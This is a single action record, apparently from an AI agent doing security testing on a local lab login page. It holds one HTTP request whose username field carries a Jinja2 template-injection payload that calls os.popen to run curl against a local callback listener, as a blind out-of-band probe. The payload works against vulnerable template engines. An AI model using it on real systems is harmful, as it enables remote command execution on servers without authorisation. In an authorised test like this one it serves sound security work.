# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 发送OOB探针后检查本地DNS/HTTP回调日志","directly_call_identifier":"test_oob_blind_channel","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username={{config.__class__.__init__.__globals__['os'].popen('curl http://127.0.0.1:9999/oob_test').read()}}\u0026password=test","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/login"},"next_movements":[{"id":"test_oob_blind","op":"done"}]}
```

